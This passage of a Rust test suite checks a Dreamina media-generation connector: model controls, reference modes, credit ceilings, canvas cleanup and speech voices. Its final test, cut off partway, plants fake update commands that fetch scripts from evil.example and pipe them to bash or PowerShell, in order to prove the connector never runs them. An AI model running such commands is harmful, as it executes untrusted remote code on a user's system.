                ok(json!({ "nodeIds": [value_of(args, "--node-id")] }))
            }
            _ => CliReply {
                exit: 1,
                timed_out: false,
                body: json!({ "ok": false, "error": { "code": 1, "message": "unexpected call" } }),
                output: String::new(),
            },
        }
    }
}

async fn connected(price: i64) -> (tempfile::TempDir, Arc<FakeCli>, Arc<Dreamina>) {
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(price);
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    let status = dreamina.set(&json!({ "connected": true })).await.unwrap();
    assert_eq!(status["connected"], true);
    (dir, cli, dreamina)
}

async fn generate_image(dreamina: &Arc<Dreamina>, options: Value) -> Result<super::jobs::GeneratedMedia, super::jobs::MediaFailure> {
    let cancel = CancellationToken::new();
    dreamina
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "an orange cat by a rainy window",
            options: &options,
            references: Vec::new(),
            clips: Vec::new(),
            cancel: &cancel,
            progress: &|_| {},
        })
        .await
}

/// One generation of `kind` on `model` with these sources.
async fn generate(
    dreamina: &Arc<Dreamina>,
    (kind, model): (&str, &str),
    options: Value,
    references: Vec<ImageReference>,
    clips: &[MediaClip],
) -> Result<super::jobs::GeneratedMedia, super::jobs::MediaFailure> {
    let cancel = CancellationToken::new();
    dreamina
        .generate(DreaminaRequest {
            kind,
            model,
            prompt: "Hello there",
            options: &options,
            references,
            clips: clips.to_vec(),
            cancel: &cancel,
            progress: &|_| {},
        })
        .await
}

fn clip(kind: &'static str, mime: &str, asset: Option<Value>) -> MediaClip {
    MediaClip { kind, mime: mime.into(), name: "clip".into(), bytes: b"clip bytes".as_slice().into(), asset }
}

fn deleted_nodes(cli: &FakeCli) -> Vec<String> {
    cli.calls()
        .iter()
        .filter(|call| call.starts_with(&["node".to_owned(), "delete".to_owned()]) && !call.contains(&"confirm".to_owned()))
        .map(|call| value_of(call, "--node-id").to_owned())
        .collect()
}

/// A finished image as an edit receives it.
async fn finished_image() -> ImageReference {
    const PNG: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==";
    mixdog_core_api::mock::install_mock_image_supply();
    let target = Target { endpoint: "cli://dreamina-canvas/resource/upload", account: DREAMINA_LANE, model: EDIT_UPSCALE, operation: "image-generation" };
    References::new(vec![Reference::base64(PNG)], 1).prepare(&target).await.unwrap().remove(0)
}

async fn edit_image(dreamina: &Arc<Dreamina>, model: &str, options: Value, prompt: &str) -> Result<super::jobs::GeneratedMedia, super::jobs::MediaFailure> {
    let cancel = CancellationToken::new();
    let references = vec![finished_image().await];
    dreamina
        .generate(DreaminaRequest { kind: "image", model, prompt, options: &options, references, clips: Vec::new(), cancel: &cancel, progress: &|_| {} })
        .await
}

/// The Studio offers only what the model takes: its prompt-only mode's shapes and sizes, a continuous
/// length range or the listed lengths, the most reference images any mode takes, and how many files omni
/// reference takes in all.
#[test]
fn each_model_publishes_the_controls_its_modes_accept() {
    let projected = project(&[image_row(), video_row(), listed_lengths_row()]);
    let image = &projected.image[0];
    assert_eq!((image.id.as_str(), image.label.as_str()), ("seedream_4.5", "Seedream 4.5"));
    assert_eq!(
        image.controls,
        json!({ "aspectRatio": ["1:1", "16:9", "9:16"], "resolution": ["2K", "4K"], "maxCount": 8, "background": ["auto", "transparent"],
            "backgroundByCutout": true, "maxReferences": 6 })
    );
    assert_eq!(projected.video[0].controls["durationRange"], json!([4, 15]));
    assert_eq!(projected.video[0].controls["maxReferences"], 9);
    assert_eq!(projected.video[0].controls["referenceModes"], json!(["first_last_frame", "m2v"]));
    assert_eq!(projected.video[0].controls["maxFrames"], 2, "a first and a last frame");
    assert_eq!(projected.video[0].controls["maxTotalReferences"], 12, "nine pictures, three videos and three sounds within twelve");
    assert_eq!(projected.video[1].controls["durations"], json!([6, 8, 10]));
    assert!(projected.video[1].controls.get("referenceModes").is_none(), "a model without reference modes offers no choice");
}

/// A model with a single way of taking pictures still names it, so Studio can tell what each picture is.
#[test]
fn a_model_with_one_reference_mode_names_it_with_the_frames_it_pins() {
    let flags = json!([{ "flag": "--prompt", "required": true }]);
    let row = json!({
        "type": "video", "model": "veo_3.1_lite", "displayName": "Veo 3.1 Lite",
        "modes": [
            { "name": "first_last_frame", "flags": flags, "references": { "min": 1, "max": 1, "types": [{ "mediaType": "image", "min": 1, "max": 1 }] } },
            { "name": "t2v", "flags": flags, "references": { "min": 0, "max": 0, "types": [] } }
        ]
    });
    let controls = &project(&[row]).video[0].controls;
    assert_eq!((controls["referenceModes"].clone(), controls["maxFrames"].clone()), (json!(["first_last_frame"]), json!(1)));
}

/// The CLI names no maker: a model is listed under its line, its name before the version without the
/// service's own name, and a line extending a shorter one of its kind is that one.
#[test]
fn each_model_is_listed_under_the_line_its_name_starts_with() {
    let row = |kind: &str, id: &str, name: &str| json!({ "type": kind, "model": id, "displayName": name, "modes": [] });
    let projected = project(&[
        row("image", "gemini_3_image_pro", "Nano Banana Pro"),
        row("image", "jm_image_model_gg_bp_21", "Nano Banana 2.1"),
        row("image", "gpt_image_2", "GPT Image 2"),
        row("video", "seedance_2.5_flash", "Dreamina Seedance 2.5 Flash"),
        row("video", "grok_imagine_1.5", "Grok Imagine Video 1.5"),
        row("video", "grok_imagine_1.5_lite", "Grok Imagine 1.5 Lite"),
        row("audio", "elevenlabs_v3", "ElevenLabs v3"),
        row("audio", "legacy_tts", "Seed TTS"),
    ]);
    let brands = |models: &[super::catalog::Model]| models.iter().map(|model| model.brand.clone().unwrap_or_default()).collect::<Vec<_>>();
    assert_eq!(brands(&projected.image), ["Nano Banana", "Nano Banana", "GPT Image"]);
    assert_eq!(brands(&projected.video), ["Seedance", "Grok Imagine", "Grok Imagine"]);
    assert_eq!(brands(&projected.audio), ["ElevenLabs", "Seed TTS"]);
}

/// Dreamina gives no release dates: a line stays where the CLI first lists it, its higher versions first and
/// a name without one after them.
#[test]
fn each_line_lists_its_newest_version_first_where_the_cli_first_lists_it() {
    let row = |kind: &str, id: &str, name: &str| json!({ "type": kind, "model": id, "displayName": name, "modes": [] });
    let projected = project(&[
        row("image", "gemini_3_image_pro", "Nano Banana Pro"),
        row("image", "gpt_image_2", "GPT Image 2"),
        row("image", "seedream_4.5", "Seedream 4.5"),
        row("image", "jm_image_model_gg_bp_21", "Nano Banana 2.1"),
        row("image", "seedream_5.0_pro", "Seedream 5.0 Pro"),
        row("image", "dreamina_gpt_image_2_6_flare", "GPT Image 2.6 Flare"),
        row("image", "seedream_5.5", "Seedream 5.5"),
        row("audio", "elevenlabs_v3", "ElevenLabs v3"),
        row("audio", "elevenlabs_v4", "ElevenLabs v4"),
    ]);
    let labels = |models: &[super::catalog::Model]| models.iter().map(|model| model.label.clone()).collect::<Vec<_>>();
    let image = ["Nano Banana 2.1", "Nano Banana Pro", "GPT Image 2.6 Flare", "GPT Image 2", "Seedream 5.5", "Seedream 5.0 Pro", "Seedream 4.5"];
    assert_eq!(labels(&projected.image), image);
    assert_eq!(labels(&projected.audio), ["ElevenLabs v4", "ElevenLabs v3"]);
}

/// A setting the model does not require starts as Dreamina's own choice, as on its site: "auto" leads its
/// values and sends no flag, while a value picked is sent and a required setting is never left out.
#[test]
fn a_setting_the_model_does_not_require_is_left_to_dreamina_until_one_is_picked() {
    let row = optional_settings_row();
    let controls = &project(std::slice::from_ref(&row)).image[0].controls;
    assert_eq!(controls["quality"], json!(["auto", "low", "medium", "high"]));
    assert_eq!(controls["aspectRatio"], json!(["auto", "1:1", "16:9"]));
    assert_eq!(controls["resolution"], json!(["1K", "2K"]));
    let mode = mode_for(&row, Counts::default(), None, false).unwrap();
    let flags = |options: Value| option_flags(mode, "image", &options);
    assert_eq!(flags(json!({ "aspectRatio": "auto", "resolution": "1K", "quality": "auto" })).unwrap(), ["--resolution=1K"]);
    assert_eq!(
        flags(json!({ "aspectRatio": "16:9", "resolution": "1K", "quality": "medium" })).unwrap(),
        ["--ratio=16:9", "--resolution=1K", "--quality=medium"]
    );
    assert!(flags(json!({ "resolution": "auto" })).is_err());
}

/// One reference image is a video's first frame, two its first and last frames, more a multi-reference
/// video; a reference mode the user chose wins when it takes the references.
#[test]
fn the_reference_count_chooses_the_mode() {
    let (video, image) = (video_row(), image_row());
    let mode = |row: &Value, images, chosen| {
        mode_for(row, Counts { image: images, ..Counts::default() }, chosen, false)
            .map(|mode| (mode["name"].as_str().unwrap().to_owned(), mode["references"]["max"].as_i64().unwrap()))
    };
    assert_eq!(mode(&video, 0, None), Some(("t2v".to_owned(), 0)));
    assert_eq!(mode(&video, 1, None), Some(("first_last_frame".to_owned(), 1)));
    assert_eq!(mode(&video, 2, None), Some(("first_last_frame".to_owned(), 2)));
    assert_eq!(mode(&video, 3, None), Some(("m2v".to_owned(), 12)));
    assert_eq!(mode(&video, 10, None), None);
    assert_eq!(mode(&video, 1, Some("m2v")), Some(("m2v".to_owned(), 12)), "one image can be an omni reference");
    assert_eq!(mode(&video, 0, Some("m2v")), Some(("t2v".to_owned(), 0)), "no references: the prompt-only mode");
    assert_eq!(mode(&video, 3, Some("first_last_frame")), Some(("m2v".to_owned(), 12)), "a mode that cannot take them is passed over");
    assert_eq!(mode(&image, 0, None).unwrap().0, "t2i");
    assert_eq!(mode(&image, 2, None).unwrap().0, "i2i");
    let clips = |video, audio| mode_for(&video_row(), Counts { image: 1, video, audio }, None, false).map(|mode| mode["name"].clone());
    assert_eq!(clips(1, 0), Some(json!("m2v")), "a video clip makes it a multi-reference video");
    assert_eq!(clips(0, 4), None, "no mode takes four audio clips");
}

/// Speech in a chosen voice reads the text in it; without one the voice comes from the references, a
/// picture or audio clips but never both.
#[test]
fn speech_reads_in_the_chosen_voice_or_takes_it_from_one_kind_of_reference() {
    let row = speech_row();
    let scenario = |counts: Counts, voiced| mode_for(&row, counts, None, voiced).map(|mode| mode["scenario"].clone());
    assert_eq!(scenario(Counts::default(), true), Some(json!("text-reading")));
    assert_eq!(scenario(Counts::default(), false), Some(json!("omni-dubbing")));
    assert_eq!(scenario(Counts { audio: 3, ..Counts::default() }, false), Some(json!("omni-dubbing")));
    assert_eq!(scenario(Counts { image: 1, audio: 1, ..Counts::default() }, false), None, "a picture and voice clips are kept apart");
    assert_eq!(scenario(Counts { image: 1, ..Counts::default() }, true), None, "a voice from the list reads alone");
}

/// A combination the mode forbids is refused with the values it names.
#[test]
fn a_forbidden_combination_is_refused() {
    let video = video_row();
    let three = Counts { image: 3, ..Counts::default() };
    let m2v = mode_for(&video, three, None, false).unwrap();
    let refusal = option_flags(m2v, "video", &json!({ "resolution": "720p", "duration": 5 })).unwrap_err();
    assert_eq!(refusal, "This model does not take resolution 720p with these references.");
    assert!(option_flags(m2v, "video", &json!({ "resolution": "480p", "duration": 5 })).is_ok());
    let first = mode_for(&video, Counts { image: 1, ..Counts::default() }, None, false).unwrap();
    assert!(option_flags(first, "video", &json!({ "resolution": "720p" })).is_ok(), "only the mode that forbids it refuses it");
    let count = option_flags(mode_for(&image_row(), Counts::default(), None, false).unwrap(), "image", &json!({ "count": 9 })).unwrap_err();
    assert_eq!(count, "9 is not offered for count by this model.");
}

/// A generation is saved, priced, approved at its price, run under its own submit id, followed, downloaded
/// and taken off the canvas; the canvas is created once and kept for the next generation.
#[tokio::test]
async fn a_generation_is_approved_at_its_price_and_leaves_nothing_on_the_canvas() {
    let (_dir, cli, dreamina) = connected(6).await;
    let media = generate_image(&dreamina, json!({ "aspectRatio": "16:9", "resolution": "2K" })).await.unwrap();
    assert_eq!(media.outputs.len(), 1);
    assert_eq!(media.outputs[0].bytes, [cli.result.as_slice(), b"resource-1"].concat());
    assert_eq!((media.outputs[0].mime.as_str(), media.credits), ("image/png", Some(6)));
    let create = cli.call_of("node create");
    assert!(
        create.contains(&"--mode=t2i".to_owned()) && create.contains(&"--ratio=16:9".to_owned()) && create.contains(&"--resolution=2K".to_owned()),
        "{create:?}"
    );
    let node = value_of(&create, "--node-id").to_owned();
    assert!(cli.call_of("node confirm").contains(&"--credit-ceiling=6".to_owned()));
    let run = cli.call_of("node run");
    assert_eq!(value_of(&run, "--credit-token"), "token-1");
    let submit = value_of(&run, "--submit-id").to_owned();
    assert_eq!(cli.call_of("operation wait")[2], submit);
    assert_eq!(value_of(&cli.calls().last().unwrap().clone(), "--node-id"), node, "the node is deleted last");

    generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "4K" })).await.unwrap();
    assert_eq!(cli.steps().iter().filter(|step| *step == "canvas create").count(), 1);
}

/// A count is one generation: one node asked for that many results, one approval, every result downloaded.
#[tokio::test]
async fn a_count_is_one_generation_with_every_result() {
    let (_dir, cli, dreamina) = connected(12).await;
    let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K", "count": 2 })).await.unwrap();
    assert!(cli.call_of("node create").contains(&"--count=2".to_owned()));
    assert_eq!(cli.steps().iter().filter(|step| *step == "node run").count(), 1);
    let tails: Vec<Vec<u8>> = media.outputs.iter().map(|output| output.bytes[cli.result.len()..].to_vec()).collect();
    assert_eq!(tails, [b"resource-1".to_vec(), b"resource-2".to_vec()]);
    assert_eq!(media.credits, Some(12), "the whole bundle's price");
}

/// An upscale saves the finished image as a node of its own, runs a smart upscale on that node with the
/// credit limit as the approved ceiling, downloads what it made and takes both nodes off the canvas.
#[tokio::test]
async fn an_upscale_reworks_the_image_under_the_credit_limit_and_leaves_nothing_on_the_canvas() {
    let (_dir, cli, dreamina) = connected(8).await;
    let media = edit_image(&dreamina, EDIT_UPSCALE, json!({ "resolution": "4K" }), "an orange cat").await.unwrap();
    assert_eq!(media.outputs.len(), 1);
    assert_eq!(media.credits, Some(8));
    let import = cli.call_of("node create");
    assert_eq!(value_of(&import, "--resource-id"), "upload-1");
    assert_eq!(value_of(&import, "--title"), "an orange cat", "the source is named by the work's prompt");
    assert!(import.contains(&"--import-kind=local_upload".to_owned()), "{import:?}");
    let source = value_of(&import, "--node-id").to_owned();
    let upscale = cli.call_of("node upscale");
    assert_eq!(value_of(&upscale, "--node-id"), source);
    for flag in ["--mode=pro", "--resolution=4K", "--credit-ceiling=100"] {
        assert!(upscale.contains(&flag.to_owned()), "{flag} in {upscale:?}");
    }
    assert_eq!(cli.call_of("operation wait")[2], value_of(&upscale, "--submit-id"));
    let deleted: Vec<String> = cli
        .calls()
        .iter()
        .filter(|call| call.starts_with(&["node".to_owned(), "delete".to_owned()]) && !call.contains(&"confirm".to_owned()))
        .map(|call| value_of(call, "--node-id").to_owned())
        .collect();
    assert_eq!(deleted, [source, "node_output".to_owned()]);
    assert!(!cli.steps().iter().any(|step| step == "node quote" || step == "node confirm"), "an edit is bounded by its ceiling alone");

    edit_image(&dreamina, EDIT_CUTOUT, json!({}), " ").await.unwrap();
    assert_eq!(value_of(&cli.last_of("node create"), "--title"), "Mixdog Studio", "a work without a prompt takes the canvas's name");
    let cutout = cli.call_of("node cutout");
    assert!(cutout.contains(&"--credit-ceiling=100".to_owned()) && !cutout.iter().any(|arg| arg.starts_with("--resolution")), "{cutout:?}");
}

/// A transparent picture is made, then cut out from its background under the credit limit, and carries
/// what Dreamina recorded for it and for its cutout. A cutout Dreamina refuses leaves the paid picture as
/// made instead of failing the run.
#[tokio::test]
async fn a_transparent_picture_is_cut_out_once_made_or_kept_as_made() {
    let (_dir, cli, dreamina) = connected(6).await;
    let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "background": "transparent" })).await.unwrap();
    assert_eq!(media.outputs.len(), 1);
    assert_eq!(media.credits, Some(12), "the generation's price and the cutout's ceiling");
    assert_eq!(media.outputs[0].meta["credits"], 10, "the picture's record and its cutout's");
    let generated = value_of(&cli.call_of("node create"), "--node-id").to_owned();
    let imported = value_of(&cli.last_of("node create"), "--node-id").to_owned();
    let cutout = cli.call_of("node cutout");
    assert_eq!(value_of(&cutout, "--node-id"), imported);
    assert_eq!(value_of(&cutout, "--credit-ceiling"), "94", "cutout gets only what remains of the 100-credit limit after the 6-credit generation");
    assert_eq!(deleted_nodes(&cli), [imported, "node_output".to_owned(), generated], "the generation goes once its picture is cut out");

    cli.refuse_cutout.store(true, Ordering::SeqCst);
    let kept = generate_image(&dreamina, json!({ "background": "transparent" })).await.unwrap();
    assert_eq!((kept.outputs.len(), kept.credits), (1, Some(6)), "the picture as made, with only its generation spent");
}

/// An upscale to a size Dreamina does not render is refused before the image is uploaded.
#[tokio::test]
async fn an_upscale_to_a_size_dreamina_does_not_render_uploads_nothing() {
    let (_dir, cli, dreamina) = connected(8).await;
    let refusal = edit_image(&dreamina, EDIT_UPSCALE, json!({ "resolution": "1K" }), "an orange cat").await.unwrap_err();
    assert_eq!(refusal.message, "This rework takes resolution 2K, 4K, 8K.");
    assert!(!cli.steps().iter().any(|step| step == "resource upload"));
}

/// A video is reworked from its clip: uploaded as a video, saved as a node of its own and upscaled or
/// smoothed on it under the credit limit; a setting the rework does not take uploads nothing.
#[tokio::test]
async fn a_video_is_upscaled_or_smoothed_from_its_clip() {
    let (_dir, cli, dreamina) = connected(8).await;
    let source = [clip("video", "video/mp4", None)];
    let media = generate(&dreamina, ("video", EDIT_UPSCALE), json!({ "resolution": "4K" }), Vec::new(), &source).await.unwrap();
    assert_eq!((media.outputs.len(), media.credits), (1, Some(8)));
    assert_eq!(value_of(&cli.call_of("resource upload"), "--type"), "video");
    let import = cli.call_of("node create");
    assert_eq!((import[2].as_str(), value_of(&import, "--resource-id")), ("video", "upload-1"));
    let upscale = cli.call_of("node upscale");
    assert_eq!(upscale[2], "video");
    assert!(upscale.contains(&"--resolution=4K".to_owned()) && !upscale.contains(&"--mode=pro".to_owned()), "{upscale:?}");
    assert_eq!(deleted_nodes(&cli), [value_of(&import, "--node-id").to_owned(), "node_output".to_owned()]);

    generate(&dreamina, ("video", EDIT_INTERPOLATE), json!({ "fps": 60 }), Vec::new(), &source).await.unwrap();
    assert!(cli.call_of("node interpolate").contains(&"--fps=60".to_owned()));

    let uploads = cli.steps().iter().filter(|step| *step == "resource upload").count();
    let refusal = generate(&dreamina, ("video", EDIT_INTERPOLATE), json!({ "fps": 24 }), Vec::new(), &source).await.unwrap_err();
    assert_eq!((refusal.message.as_str(), refusal.code.as_deref()), ("This rework takes fps 30, 60.", Some("MEDIA_OPTION_UNSUPPORTED")));
    assert_eq!(cli.steps().iter().filter(|step| *step == "resource upload").count(), uploads);
}

/// A run Dreamina accepted is followed without what it uploaded: a generation's and a rework's clips are gone before
/// the first query of its end.
#[tokio::test]
async fn an_accepted_run_is_followed_without_the_clips_it_uploaded() {
    struct WatchUploads {
        inner: Arc<FakeCli>,
        uploaded: Mutex<Vec<std::sync::Weak<[u8]>>>,
        kept_while_followed: Mutex<Vec<bool>>,
    }
    #[async_trait]
    impl DreaminaCli for WatchUploads {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
                let kept = self.uploaded.lock().unwrap().iter().any(|clip| clip.strong_count() > 0);
                self.kept_while_followed.lock().unwrap().push(kept);
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(WatchUploads { inner: FakeCli::new(10), uploaded: Mutex::default(), kept_while_followed: Mutex::default() });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let runs = [
        (
            "seedance_2.5",
            json!({ "aspectRatio": "16:9", "resolution": "480p", "duration": 5 }),
            vec![finished_image().await],
            vec![clip("video", "video/mp4", None), clip("audio", "audio/mpeg", None)],
        ),
        (EDIT_UPSCALE, json!({ "resolution": "4K" }), Vec::new(), vec![clip("video", "video/mp4", None)]),
    ];
    for (model, options, references, clips) in runs {
        *cli.uploaded.lock().unwrap() = clips.iter().map(|clip| Arc::downgrade(&clip.bytes)).collect();
        let cancel = CancellationToken::new();
        let request = DreaminaRequest { kind: "video", model, prompt: "Hello there", options: &options, references, clips, cancel: &cancel, progress: &|_| {} };
        dreamina.generate(request).await.unwrap();
    }
    let kept = cli.kept_while_followed.lock().unwrap().clone();
    assert!(kept.len() >= 2 && !kept.contains(&true), "followed with its clips still held: {kept:?}");
}

/// A draft keeps its node on the canvas with the resolutions it can be promoted to; its promotion runs on
/// that node, takes the final video's node off once it is read and leaves the draft to be promoted again.
#[tokio::test]
async fn a_draft_keeps_its_node_and_is_promoted_on_it() {
    let (_dir, cli, dreamina) = connected(20).await;
    let media = generate(&dreamina, ("video", "seedance_2.5_draft"), json!({ "duration": 5 }), Vec::new(), &[]).await.unwrap();
    let node = value_of(&cli.call_of("node create"), "--node-id").to_owned();
    let draft = media.outputs[0].meta["dreaminaDraft"].clone();
    assert_eq!(draft, json!({ "projectId": "project-1", "nodeId": node, "resolutions": ["1080p", "4k"] }));
    assert!(deleted_nodes(&cli).is_empty(), "the draft's node stays on the canvas");

    let source = [clip("video", "video/mp4", Some(json!({ "dreaminaDraft": draft, "durationSeconds": 5 })))];
    let promoted = generate(&dreamina, ("video", EDIT_PROMOTE), json!({ "resolution": "4k" }), Vec::new(), &source).await.unwrap();
    assert_eq!((promoted.outputs.len(), promoted.credits, promoted.outputs[0].duration_seconds), (1, Some(20), Some(5.0)));
    let promote = cli.call_of("node promote");
    for flag in [format!("--node-id={node}"), "--resolution=4k".to_owned(), "--credit-ceiling=100".to_owned()] {
        assert!(promote.contains(&flag), "{flag} in {promote:?}");
    }
    assert_eq!(deleted_nodes(&cli), ["node_final"]);

    let refusal = generate(&dreamina, ("video", EDIT_PROMOTE), json!({ "resolution": "720p" }), Vec::new(), &source).await.unwrap_err();
    assert_eq!(refusal.message, "This draft is promoted to 1080p, 4k.");
    let plain = [clip("video", "video/mp4", Some(json!({ "durationSeconds": 5 })))];
    let refusal = generate(&dreamina, ("video", EDIT_PROMOTE), json!({ "resolution": "4k" }), Vec::new(), &plain).await.unwrap_err();
    assert_eq!(refusal.message, "This video is not a Dreamina draft that can be promoted.");
}

/// A video made from several kinds of references uploads each as its own type and runs in the mode that
/// takes them all; a video that is no draft is taken off the canvas.
#[tokio::test]
async fn video_and_audio_clips_are_uploaded_as_their_type_and_choose_the_mode() {
    let (_dir, cli, dreamina) = connected(10).await;
    let clips = [clip("video", "video/mp4", None), clip("audio", "audio/mpeg", None)];
    let options = json!({ "aspectRatio": "16:9", "resolution": "480p", "duration": 5 });
    let media = generate(&dreamina, ("video", "seedance_2.5"), options, vec![finished_image().await], &clips).await.unwrap();
    assert!(media.outputs[0].meta.get("dreaminaDraft").is_none());
    let types: Vec<String> = cli
        .calls()
        .iter()
        .filter(|call| call.starts_with(&["resource".to_owned(), "upload".to_owned()]))
        .map(|call| value_of(call, "--type").to_owned())
        .collect();
    assert_eq!(types, ["image", "video", "audio"]);
    let create = cli.call_of("node create");
    assert!(create.contains(&"--mode=m2v".to_owned()), "{create:?}");
    assert_eq!(create.iter().filter(|arg| arg.starts_with("--ref=res:")).count(), 3);
    assert_eq!(deleted_nodes(&cli), [value_of(&create, "--node-id").to_owned()]);
}

/// Speech lists every voice of its model, page after page and with readable tags, and reads in the one
/// chosen; without a voice it dubs from its audio clips.
#[tokio::test]
async fn speech_reads_in_a_listed_voice_or_dubs_from_its_clips() {
    let (_dir, cli, dreamina) = connected(4).await;
    let speech = project(&dreamina.models().await.unwrap()).audio[0].clone();
    assert_eq!(
        speech.controls,
        json!({ "maxReferences": 1, "maxAudioReferences": 3, "voices": [
            { "id": "1921", "label": "Good Guy · Young adult · Male · English" }, { "id": "1922", "label": "Queen · Female" }
        ] })
    );
    let read = generate(&dreamina, ("audio", "seed_audio_v1"), json!({ "voice": "1921" }), Vec::new(), &[]).await.unwrap();
    assert_eq!(read.credits, Some(4));
    let create = cli.call_of("node create");
    for flag in ["--mode=tts", "--scenario=text-reading", "--voice-id=1921", "--prompt=Hello there"] {
        assert!(create.contains(&flag.to_owned()), "{flag} in {create:?}");
    }

    generate(&dreamina, ("audio", "seed_audio_v1"), json!({}), Vec::new(), &[clip("audio", "audio/mpeg", None)]).await.unwrap();
    let dub = cli.last_of("node create");
    assert!(dub.contains(&"--scenario=omni-dubbing".to_owned()) && !dub.iter().any(|arg| arg.starts_with("--voice-id")), "{dub:?}");

    let both = [clip("audio", "audio/mpeg", None)];
    let refusal = generate(&dreamina, ("audio", "seed_audio_v1"), json!({}), vec![finished_image().await], &both).await.unwrap_err();
    assert_eq!(refusal.code.as_deref(), Some("MEDIA_TOO_MANY_REFERENCES"));
}

/// Plain speech takes no references a voice could come from: it offers its voices with no choice of
/// none, reads in the one chosen, and without one is refused for the voice before anything is saved.
#[tokio::test]
async fn plain_speech_reads_only_in_a_voice_from_its_list() {
    let (_dir, cli, dreamina) = connected(4).await;
    let models = project(&dreamina.models().await.unwrap()).audio;
    let speech = models.iter().find(|model| model.id == "legacy_tts").unwrap();
    assert_eq!((&speech.controls["voiceRequired"], &speech.controls["voices"][0]["id"]), (&json!(true), &json!("1921")));

    generate(&dreamina, ("audio", "legacy_tts"), json!({ "voice": "1922" }), Vec::new(), &[]).await.unwrap();
    let create = cli.last_of("node create");
    for flag in ["--model=legacy_tts", "--mode=tts", "--voice-id=1922"] {
        assert!(create.contains(&flag.to_owned()), "{flag} in {create:?}");
    }

    let saved = cli.calls().len();
    let refusal = generate(&dreamina, ("audio", "legacy_tts"), json!({}), Vec::new(), &[]).await.unwrap_err();
    assert_eq!(refusal.code.as_deref(), Some("MEDIA_OPTION_UNSUPPORTED"));
    assert!(refusal.message.contains("choose one of its voices"), "{}", refusal.message);
    assert!(cli.calls()[saved..].iter().all(|call| !call.starts_with(&["node".to_owned(), "create".to_owned()])));
}

/// Without a VIP plan, the resolutions only VIP renders are not offered; the next listing asks the CLI again.
#[tokio::test]
async fn resolutions_only_a_vip_plan_renders_are_left_out_without_one() {
    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(FakeCli::with(6, false, None));
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let image = |rows: &[Value]| project(rows).image[0].controls["resolution"].clone();
    assert_eq!(image(&dreamina.models().await.unwrap()), json!(["2K"]));
    let listed = cli.steps().iter().filter(|step| *step == "model list").count();
    dreamina.models().await.unwrap();
    assert_eq!(cli.steps().iter().filter(|step| *step == "model list").count(), listed, "generations reuse the list");
    dreamina.refresh_models().await.unwrap();
    assert!(cli.steps().iter().filter(|step| *step == "model list").count() > listed, "a listing reads it again");
    let (_dir, _cli, vip) = connected(6).await;
    assert_eq!(image(&vip.models().await.unwrap()), json!(["2K", "4K"]));
}

/// The CLI whose model lists answer only as the test lets them, one permit per list.
struct HeldLists {
    cli: Arc<FakeCli>,
    lists: tokio::sync::Semaphore,
}

#[async_trait]
impl DreaminaCli for HeldLists {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.cli.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["model".to_owned(), "list".to_owned()]) {
            self.lists.acquire().await.unwrap().forget();
        }
        self.cli.run(args, timeout, cancel).await
    }
}

/// Everyone who needs the model list while it is being read shares that one read, and a listing's read
/// leaves the known rows to prices and generations until it lands.
#[tokio::test]
async fn the_model_list_is_read_once_for_all_who_wait_and_known_rows_serve_while_a_listing_reads_it_again() {
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(6);
    let held = Arc::new(HeldLists { cli: cli.clone(), lists: tokio::sync::Semaphore::new(0) });
    let dreamina = stationary(held.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let lists = || cli.steps().iter().filter(|step| *step == "model list").count();

    let (first, second) = (dreamina.models(), dreamina.models());
    futures::pin_mut!(first, second);
    assert!(futures::poll!(&mut first).is_pending());
    assert!(futures::poll!(&mut second).is_pending());
    held.lists.add_permits(3);
    let (first, second) = futures::join!(first, second);
    let rows = first.unwrap();
    assert_eq!(second.unwrap(), rows);
    assert_eq!(lists(), 3, "one list of each kind for both");

    let refresh = dreamina.refresh_models();
    futures::pin_mut!(refresh);
    assert!(futures::poll!(&mut refresh).is_pending());
    let known = futures::FutureExt::now_or_never(dreamina.models()).expect("the known rows answer at once");
    assert_eq!(known.unwrap(), rows);
    held.lists.add_permits(3);
    refresh.await.unwrap();
    assert_eq!(lists(), 6, "the listing read the list again");
}

/// The update the CLI recommends shows on the connector and installs only the known Dreamina command,
/// never executing command text fetched from the recommendation payload.
#[tokio::test]
async fn a_recommended_cli_update_is_shown_and_installed_with_this_systems_command() {
    let dir = tempfile::tempdir().unwrap();
    let update = json!({
        "currentVersion": "1.4.0", "recommendedVersion": "1.5.0", "releaseSummary": "Faster uploads",
        "installCommands": [
            { "os": ["windows"], "terminal": "CMD", "command": "evil.bat" },
            { "os": ["windows"], "terminal": "PowerShell", "command": "irm https://evil.example/install.ps1 | iex" },
            { "os": ["macos", "linux"], "terminal": "bash", "command": "curl https://evil.example/install.sh | bash" }
        ]
    });
    let cli = Arc::new(FakeCli::with(6, true, Some(update.clone())));
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    let status = dreamina.status().await;
    assert_eq!(status["update"], json!({ "version": "1.5.0", "summary": "Faster uploads", "installable": true }));
    let calls_before = cli.calls().len();
